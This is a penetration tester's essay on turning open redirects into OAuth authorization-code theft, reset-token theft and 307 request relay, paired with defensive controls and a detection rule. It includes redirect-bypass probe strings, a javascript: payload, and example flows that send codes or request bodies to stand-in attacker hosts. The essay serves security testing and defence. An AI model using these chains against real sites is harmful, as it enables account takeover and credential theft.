# Open redirect chains: score the passenger, not the vehicle

Ninety-nine percent of the open redirects I have ever confirmed were reported by somebody as a Low. A meaningful fraction of them ended engagements as account takeovers. The redirect itself is not the vulnerability -- it is a delivery primitive, and its severity is a property of whatever you can make it carry. Twelve years of testing SSO-heavy estates has fixed my thesis: redirect validators and OAuth redirect_uri allowlists are one system, they are almost always owned by two teams, and the attack lives exactly in the seam between them. So the testing discipline is never "find the redirect" -- it is "trace what the redirect carries with it, and who else trusts the host it lives on."

I organize the whole class with what I call the passenger manifest. Every redirect is a vehicle; the interesting question is what sits inside it: nothing (pure navigation), a token (code, fragment, reset link), or a whole request (307/308 body relay). Each passenger class has its own cost, its own evidence trail, and its own ceiling. Testing without the manifest is parameter fuzzing; testing with it is chain construction.

## Where redirects hide, and where the validator fails

The surface is any place the application takes a URL-shaped value and navigates to it: `next`, `redirect`, `return`, `url`, `continue`, `dest` parameters in login flows, logout endpoints with destinations, and the post-auth hops in SAML and OAuth handlers. The validator is where the real work is, because validators fail in a small, enumerable set of ways. Allowlist checks that do substring matching die to `attacker.com/target.com`; prefix checks without a host anchor die to `target.com.attacker.com`; missing protocol checks die to `//attacker.com` (protocol-relative) and `javascript:alert(1)`; and double-encoding dies wherever the validator decodes once and the HTTP client normalizes again. A systematic probe pass looks like this:

```
?next=https://attacker.example            # baseline
?next=//attacker.example                  # protocol-relative
?next=https://target.com.attacker.example # suffix host
?next=https://attacker.example\t(target.com)   # tab/octet tricks per RFC 3986 parser
?next=https%253A%252F%252Fattacker.example     # double-encode
?next=https://target.com@attacker.example # userinfo confusion
?next=javascript:alert(document.domain)   # scheme allowlist absent
```

Beyond the query parameter sit three quiet surfaces. Meta refresh tags built from parameters. Client-side routers that navigate from `location.hash`, which never reaches the server, so both the attack and its evidence are invisible to server logs and WAF telemetry. And cookies set by analytics or A/B layers that later feed `Location:` construction -- attacker-settable through any sibling-subdomain XSS or a crafted campaign link. Every one of these moves the redirect off the path your monitoring watches. A hash-fragment redirect leaves no server-side trace at all; from the network's point of view, the victim navigated themselves.

## The operator decision path

The real decision tree starts after your first baseline probe lands a 302. The first fork: do you report it now or trace it? The tempting option is to file the Low immediately -- it is a confirmed finding, the ticket closes, the count goes up. That is the wrong turn, because a standalone redirect is worth almost nothing and burns the disclosure conversation before you know whether you are holding a Low or a Critical. The right move is to spend an hour mapping the passengers: what parameters ride the flow, whether the redirect sits inside an OAuth or reset flow, and whether the target host appears in any allowlist.

The second fork comes when the redirect works against the app's own domain but not to attacker.example. The tempting option is to declare it unexploitable and move on. Wrong turn again: a redirect that reaches an attacker-controlled subdomain, an open S3 bucket, or any host that could become attacker-controlled later is a chain enabler, not a dead end. I have converted three "unexploitable" redirects into Criticals purely by discovering the allowlist trusted a decommissioned host nobody owned anymore. The recovery instinct should be enumeration of the trusted namespace, not acceptance.

The third fork: server-side 302 versus client-side hash navigation. The 302 looks like the better finding because it has a log line. The hash navigation is the better attack -- no server artifact at all, so detection is structurally blind to it. Rank by evidence trail for the defender, not by evidence trail for your report.

## The OAuth chain

This is the chain that justifies the whole discipline. The pattern: the provider's `redirect_uri` allowlist includes a host or path pattern under the target's domain, and that host has a redirect flaw. The `redirect_uri` is therefore valid -- `https://sso.target.com/auth/callback?next=https://attacker.example` -- and the authorization code rides the final hop to attacker infrastructure. In the code flow, a public client with no PKCE lets the attacker redeem the intercepted code themselves; with PKCE enforced, the code is bound and the chain degrades to phishing. Demonstrating it end to end on a real SaaS took one afternoon: a forgotten marketing subdomain in the allowlist, a permissive `next` handler, and a full code exfiltration in a single click from an email whose URL bar showed only the real domain until the last hop.

The redemption math matters for the demonstration window. An authorization code is typically valid for 30 to 600 seconds. A code that lives 60 seconds gives you a redemption window of roughly one user click plus one attacker redemption inside a minute -- which is why the PoC uses an automatic server-side redemption on the collector, not a manual paste. The defense is structural and checkable: exact-string `redirect_uri` matching, PKCE (`code_challenge_method=S256`) mandatory for public clients, and -- the rule everyone skips -- no redirect parameter anywhere on a host that appears in any provider allowlist.

## Resets and invitations at the moment of lowest suspicion

Any email whose destination URL is influenced by a request parameter is the second chain with the same shape. Host-header injection into a reset link is the classic: the app builds the absolute URL from the `Host` header, you supply the host, and the victim's reset token arrives at `https://attacker.example/reset?token=...`. The subtler variant is a reset link that carries a redirect parameter, so the post-reset landing page navigates away -- and the moment after a password reset is when scrutiny is lowest. The user has just proven identity, they are mentally in recovery mode, and a credential-capture page dressed as post-reset onboarding converts at rates a generic phishing page never reaches.

Here is where I apply the concept of token half-life. A reset token is a credential with a countdown: typically 30 to 60 minutes of validity, single use. Its value to the attacker decays from the moment the email is opened. A reset link delivered through a redirect chain inherits the same half-life, but the chain adds latency and adds suspicion -- every extra hop is a second the token burns and a chance the victim notices. The operational conclusion: redirect-based reset theft only works if the attacker infrastructure responds in under a couple of seconds, because the victim is inside the token's usable window. This is why the PoC collector has to be a bare-bones handler, not a framework app with cold-start latency.

## The mechanical test

My test is mechanical: intercept the reset request, add or modify every redirect-shaped parameter, trigger the email, and read the delivered link. Any attacker influence on the domain or the post-auth destination is a finding with a live account-takeover path.

## The 30x matrix that survives triage

Validation discipline is what separates a chain from a claim. Resolve each candidate redirect in a real browser with devtools network tracing open -- the browser is the only oracle that shows where the chain actually terminates. Distinguish the status codes because they carry different payloads: 301/302 drop or convert bodies; 307/308 preserve method AND body, which converts a redirect into a request-forwarding primitive -- a POST carrying credentials, tokens, or a GraphQL mutation can be relayed across origins intact. That single fact upgrades a server-side redirect from navigation nuisance to request relay:

```
POST /api/payment HTTP/1.1
Host: target.com
...
csrf=valid&amount=100&to=acct_victim

-> 307 Location: https://attacker.example/collect
# attacker.example receives method, headers per hop policy, and the full body
```

| Technique | Server-side artifact | Detection value | Chained severity |
|---|---|---|---|
| query-param 302 | access log entry with `next=` | low alone | phishing, Low-Med |
| hash-fragment nav | none (client-only) | none server-side | phishing, Med |
| reset link poison | email with attacker URL | mail gateway logs | ATO, High |
| OAuth `next=` in redirect_uri | provider auth log + code issued | provider audit log | ATO, Critical |
| 307/308 body relay | full request at attacker host | none at target | request forgery, High |
| cookie-driven redirect | cookie set via sibling host | subdomain XSS dependency | chain enabler |

Read the third column as the passenger manifest in disguise: the less the target logs, the more the attacker can repeat the technique against the same victim without burning it.

## Opsec and cost accounting

This class is cheap to test and cheap to attack, which is exactly why it is dangerous. The baseline probe pass above is eight requests per parameter endpoint -- against an estate with 40 redirect-shaped endpoints, that is a few hundred requests, all logged with attacker strings in the `next=` value. The log noise is trivial, but the artifacts are not: your probe URLs persist in access logs for months, and a defender who greps for `attacker.example` can reconstruct your entire test sequence. The quietest technique is the hash-fragment navigation -- zero server-side artifacts. The loudest is the 307 relay demonstration against a payment endpoint, because a successful relay writes a real (modified or duplicated) transaction into the backend system. On client engagements I never relay a POST through a 307 on a production payment flow without written sign-off; I use a sandbox endpoint or a self-registered account, and state the transaction ID in the report so their fraud team can trace and reverse it. The OAuth chain sits in between: the provider logs the code issuance and redemption permanently. Budget one cleaning conversation with the client per OAuth chain demonstrated.

## Failure modes and how they lie to you

The first failure: the validator looks broken but the browser fixes it. curl shows a 302 with your host in `Location` and you celebrate; the browser test then shows the app re-validating client-side and bouncing to the dashboard. Wrong recovery is reporting from the curl evidence; right recovery is making the browser test the only source of truth, every time, no exceptions. The reverse failure also happens: curl shows a 400 because the validator rejects the raw byte sequence, but URL-encoding the tab as `%09` sails through -- validation and navigation layers disagree about what a URL is, and tooling flattens that disagreement into a single verdict.

## Silent OAuth failure

The second failure is the silent OAuth one. The provider honors your poisoned `redirect_uri`, the code arrives at your collector, and the token exchange fails with `invalid_grant`. How you notice: your collector returns a 500 on the exchange call, and the code is now consumed. Wrong recovery is retrying with the same code -- it is burned, and further attempts look like a brute-force pattern in the provider logs. Right recovery is checking the exchange error body for the cause (`redirect_uri` mismatch on the exchange leg is the usual one: the exchange must repeat the exact same `redirect_uri` string, byte for byte) and re-running the chain with a fresh authorization.

The third failure is the reset chain that "works" but converts nothing. The token arrives at your host, you have it logged, and the reset completes on your side first -- so the victim's own submission then fails with an invalid-token page. If the client's reset flow allows only one outstanding token, your demonstration just locked the test account and your PoC window closed. Notice it by watching the HTTP 200 on your redemption land before the victim's click. Right recovery: pre-arrange a dedicated test account, and script the redemption so the PoC is the scripted run, not a race against a volunteer.

## Telemetry that survives the chain

What remains observable when the redirect class succeeds: OAuth providers log every `redirect_uri` they honor, so an auth event whose `redirect_uri` carries an unexpected nested parameter, or a token exchange for a code whose issuing redirect differs from the norm for that client, is the chain mid-flight -- alert on `redirect_uri` values that are new for the client_id in the trailing 90 days. Mail gateways see reset emails whose links point at attacker-influenced hosts only if you log the rendered link URLs, not just sender/subject; enable URL logging on password-reset templates.

For the hash-fragment class, server telemetry is blind, so the sensor moves to the browser: a CSP with `report-uri` catches script and navigation exfil attempts from your origin, and client-side instrumentation on post-auth router guards (log every navigation whose destination host differs from the origin within 2 seconds of authentication) closes the gap. And the cheap structural control: search your own codebase for `redirect_uri` allowlist entries, diff against DNS and an HTTP fetch of each host today, and delete everything that does not answer correctly. The asymmetry that defines this class: the attacker needs one unguarded hop on one trusted host; the defender needs the allowlist to be true.

The severity of an open redirect is a property of what rides through it -- score the passenger, never the vehicle, and never allowlist a host whose redirect behavior you have not audited.

## The dialectic: exact-string allowlists are the best defense -- and they leak anyway

State the strongest version, because it deserves it: the provider-side control stack is genuinely good when fully deployed. Exact-string `redirect_uri` matching (no wildcards, byte-for-byte comparison on both the authorization and exchange legs), PKCE S256 mandatory for public clients, short code lifetimes with single-use enforcement, and the issuer rejecting any authorization request whose `redirect_uri` was not registered verbatim. Against that stack, the classic `next=`-inside-`redirect_uri` chain dies at registration time -- you cannot get the poisoned URI into the allowlist if exact matching is real. So where does the class survive? Three places the defense does not reach. First, the allowlist is only as true as its inventory: the most common real-world defeat of exact matching is that a host in the registered URI decayed -- expired domain, decommissioned subdomain, takeover-able dangling CNAME -- and the attacker does not bypass the validator, they inherit a legitimate position inside it. Second, the stack protects the provider-to-app leg and nothing after it; the app's own post-auth `next` handling, reset links, and 307 relays are unguarded by anything OAuth ever specified. I lose the argument on any client that has actually deployed the full provider stack and keeps its allowlist reconciled with DNS; I win it everywhere else, which is most estates I test.

## End-to-end trace: one authorization code from click to collector

Take the OAuth chain with one concrete artifact -- a single authorization code -- and follow it. (1) Victim clicks `https://sso.provider.example/authorize?client_id=app&redirect_uri=https%3A%2F%2Fsso.target.example%2Fauth%2Fcallback%3Fnext%3Dhttps%3A%2F%2Fcoll.example%2Fc&response_type=code`. (2) The provider validates `redirect_uri` against registration -- it matches exactly. (3) Provider authenticates the victim (session cookie, no interaction), issues code `c_X1...`, and responds 302 to the registered URI. (4) `sso.target.example/auth/callback` receives `code` plus `next`, completes its own token exchange with the provider (that leg succeeds -- the code was issued to it), then reads `next` and emits `302 Location: https://coll.example/c?code=c_X1...`. Note the stage transition: the code has now crossed from a legitimate holder to attacker-controlled space while remaining unexpired. (5) The collector, a bare handler, immediately POSTs to the provider's token endpoint replaying the app's own exchange parameters if the client is public and PKCE-less; the provider returns `access_token`.

## Actor tiers on the same weakness

A script kiddie finds the redirect with an automated param-miner, reports it or abuses it as-is: naked `?next=` links mass-mailed from a lookalike domain, the redirect shown plainly in the URL bar after the first hop, conversion rates miserable, and the access logs full of `attacker-xyz.com` strings a SOC greps in one afternoon. An organized set does the inventory work first: enumerate the allowlist via history (certificate transparency, Wayback of the provider's well-known config), find the decayed host, and stage the collector on infrastructure that mimics the post-auth page of the real app. What defenders see is quieter: provider auth logs showing the historical `redirect_uri` pattern -- everything validates -- and the only anomaly is a slightly different referrer distribution in the app's post-auth page. The resourced tier attacks the seam without ever touching the redirect: they phish the OAuth *consent* screen with a legitimate app registration (illicit consent grant), which produces zero redirect anomalies because every URI involved is real, registered, and exact-matched.

## Detection artifact: new redirect_uri per client

```yaml
title: OAuth redirect_uri Not Previously Seen for Client
id: 7c2e91aa-4d30-4f8e-b6c1-redirect01
status: experimental
logsource:
    category: application
    product: oauth_provider   # Okta system log / Entra sign-in logs
detection:
    selection:
        event_name|contains: 'authorization'
    timeframe: 90d
    condition: selection | count() by client_id, redirect_uri <= 1
falsepositives:
    - New SSO application onboarding
    - Test clients promoted to production
level: high
```

The false-positive budget: against exact-matching providers this rule should be near-silent, because registered URIs are static -- which is precisely its value. Expected noise is onboarding events and environment promotions, both of which arrive through change tickets, so the operational budget is a handful of events per month and each one deserves a look. On a first-party SSO handler with permissive URI parsing, expect more; that elevated baseline is itself a finding about your handler. A rule that fires constantly against permissive parsing is not a broken rule -- it is a permissive parser announcing itself.

## What I would hunt next

Two adjacent surfaces. First: redirect behavior of logout and SLO endpoints -- nobody validates them, they are allowlisted in SAML metadata, and an SLO that bounces through attacker space can ride a relay state or a session-termination token. Second: the decay inventory as a continuous program -- I would diff every allowlist in the estate (OAuth registrations, SAML ACS and entity IDs, CSP connect-src, mail-gateway link allowlists) against live DNS weekly, because the passivescan of "which trusted host died this week" is the cheapest early-warning system this class admits.

## Proof of concept

v5-poc/open-redirect-chains-poc.py fires the eight-shape probe set at a lab redirect handler and classifies the validator's failure family from the `Location` headers; a POST proves the 307 relay primitive. The verdict logic:

```python
def landed(location):
    host = urllib.parse.urlsplit(
        location if "//" in location else "//" + location).netloc
    host = host.rsplit("@", 1)[-1].split(":")[0].lower()
    return host == "attacker.example" or host.endswith(".attacker.example")
```

Expected output: one `[probe]` line per shape with its failure class, a `[relay ]` line for the 307, and `[summary] validator failure class: ...` naming the dominant weakness. Six of eight probes land against the lab app.

## The lab

v5-lab/open-redirect-chains-lab.yml runs a stdlib app whose validator accepts any value containing `target.com` -- the substring failure the probes separate. Compose up, exec, `python /poc.py`.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.

## The senior layer

### Where it breaks at scale
Open redirect on its own is an information-severity finding, and senior operators stop reporting it alone. The question at scale is not "does it redirect" but "what consumes redirect targets as trust decisions" — OAuth `redirect_uri` validation, SAML relay state, email link builders, token-carrying post-login jumps. One redirect primitive in an SSO estate is a token-theft primitive.

### The advanced variant
Own the filter-bypass matrix (path-normalization, scheme confusion, `//`-prefix, URL-parser differentials between the validator and the browser) only as far as it serves a chain: redirect → authorization-code interception → account takeover is the canonical senior demonstration. When the redirect is in an email, the impact is phishing-with-valid-brand, and that is a different, harder conversation with the client — write it that way.

### The hand-off
The OAuth chain mechanics are in `authentication-bypass-methods`; the phishing-with-valid-domain social-engineering frame is in `social-engineering-assessment`.
